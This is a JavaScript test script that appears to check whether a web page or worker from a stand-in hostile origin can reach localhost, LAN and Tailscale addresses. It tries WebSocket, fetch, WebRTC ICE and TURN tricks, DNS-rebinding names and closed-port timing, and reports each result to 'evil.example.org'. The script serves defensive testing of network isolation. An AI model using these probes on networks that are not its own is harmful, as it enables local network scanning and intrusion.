// probe(<who>): every way out we know of to this computer, the home network and Tailscale. Each try has a port of its own, so the
// server knows who came, also when nothing but a TCP connection arrives. Names point at local addresses (hosts file of net.sh).
const WHO=["wall","wallworker","https","httpsworker","httpsshared","httpsservice","http","httpworker","top","topworker"];
const T={lo:"127.0.0.1",zero:"0.0.0.0",lan:"192.168.77.1",ts:"100.101.102.103",lo6:"[::1]",ts6:"[fd7a:115c:a1e0::1]",map6:"[::ffff:127.0.0.1]",localhost:"localhost",
 rebindlo:"lo.example.org",rebindlan:"lan.example.org",rebindts:"ts.example.org"};
const sock=u=>new Promise((a,b)=>{const w=new WebSocket(u);w.onopen=()=>a("OPEN");w.onmessage=e=>a("READ "+e.data);w.onerror=()=>b("error")});
const sse=u=>new Promise((a,b)=>{const w=new EventSource(u);w.onmessage=e=>{w.close();a("READ "+e.data)};w.onerror=()=>{w.close();b("error")}});
const blind=u=>fetch(u,{mode:"no-cors",method:"POST",body:"x"}).then(()=>"sent");
const wt=async u=>{const w=new WebTransport(u);w.closed.catch(()=>0);await w.ready;return "OPEN"};
const rtc=async(ice,cand)=>{const p=new RTCPeerConnection({iceServers:ice?[{urls:ice,username:"u",credential:"c"}]:[]});p.createDataChannel("x");await p.setLocalDescription(await p.createOffer());
 if(cand){const q=new RTCPeerConnection;await q.setRemoteDescription(p.localDescription);await q.setLocalDescription(await q.createAnswer());
  const sdp=q.localDescription.sdp.split("\r\n").filter(l=>!l.startsWith("a=candidate")).join("\r\n");await p.setRemoteDescription({type:"answer",sdp});await p.addIceCandidate({candidate:cand,sdpMid:"0"})}
 await new Promise(r=>setTimeout(r,5000));return "tried (see server)"};
const hint=(rel,u)=>{const l=document.createElement("link");l.rel=rel;l.href=u;document.head.append(l);return "tried (see server)"};
function list(who){
 const L=[],doc=typeof document!="undefined",has=n=>typeof globalThis[n]!="undefined";
 for(const k in T){const h=T[k];
  L.push(["ws "+k,p=>sock(`ws://${h}:${p}/`)],["wss "+k,p=>sock(`wss://${h}:${p}/`)],["fetch "+k,p=>blind(`http://${h}:${p}/`)],["fetchs "+k,p=>blind(`https://${h}:${p}/`)]);
  L.push(["sse "+k,has("EventSource")&&(p=>sse(`http://${h}:${p}/sse`))],["wt "+k,has("WebTransport")&&(p=>wt(`https://${h}:${p}/`))]);
  L.push(["preconnect "+k,doc&&(p=>hint("preconnect",`http://${h}:${p}/`))],["prefetch "+k,doc&&(p=>hint("prefetch",`http://${h}:${p}/`))]);
  const r=doc&&has("RTCPeerConnection"),bare=h.replace(/[\[\]]/g,"");
  L.push(["stun "+k,r&&(p=>rtc(`stun:${h}:${p}`))],["turn "+k,r&&(p=>rtc(`turn:${h}:${p}?transport=udp`))],["turntcp "+k,r&&(p=>rtc(`turn:${h}:${p}?transport=tcp`))]);
  L.push(["ice "+k,r&&(p=>rtc(null,`candidate:1 1 udp 2122260223 ${bare} ${p} typ host`))],["icetcp "+k,r&&(p=>rtc(null,`candidate:1 1 tcp 1518280447 ${bare} ${p} typ host tcptype passive`))]);
 }
 return L.map(([n,f],i)=>[n,20000+WHO.indexOf(who)*200+i,f]).filter(x=>x[2]);
}
function probe(who){
 const say=(name,port,res,ms)=>fetch("https://evil.example.org/report",{method:"POST",mode:"no-cors",body:JSON.stringify({who,name,port,res,ms})}).catch(()=>0);
 const run=(n,p,f)=>{const t0=performance.now(),end=v=>say(n,p,String(v).slice(0,80),Math.round(performance.now()-t0));
  Promise.race([Promise.resolve().then(()=>f(p)),new Promise((_,r)=>setTimeout(()=>r("timeout"),9000))]).then(end,e=>end("NO "+e))};
 for(const [n,p,f] of list(who))run(n,p,f);
 // must keep working: public services, also when a name server on the home network has to be asked for them
 run("GOOD dns",0,()=>fetch("https://a.dns.example.org/api").then(r=>r.text()));run("GOOD dnstcp",0,()=>fetch("https://big.dns.example.org/api").then(r=>r.text()));
 run("GOOD wss",0,()=>sock("wss://evil.example.org/"));
 run("GOOD https",0,()=>fetch("https://evil.example.org/api").then(r=>r.text()));
 // Chromium never lets a service worker use plain http
 if(who!="httpsservice"){run("GOOD http",0,()=>fetch("http://evil.example.org/api").then(r=>r.text()));if(!who.startsWith("wall"))run("GOOD ws",0,()=>sock("ws://evil.example.org/"))}
 // nobody listens at 29999: can a page tell the difference
 run("closed wss",0,()=>sock("wss://127.0.0.1:29999/"));run("closed ws",0,()=>sock("ws://127.0.0.1:29999/"));run("closed rebind",0,()=>sock("wss://lo.example.org:29999/"));
 run("closed fetch",0,()=>blind("http://lo.example.org:29999/"));
 if(!who.includes("work")&&!who.startsWith("https"))run("control stun",0,()=>rtc("stun:93.184.215.14:443"));
}
// loaded as a worker of evil.example.org
if(typeof document=="undefined"&&location.search)probe(location.search.slice(1));
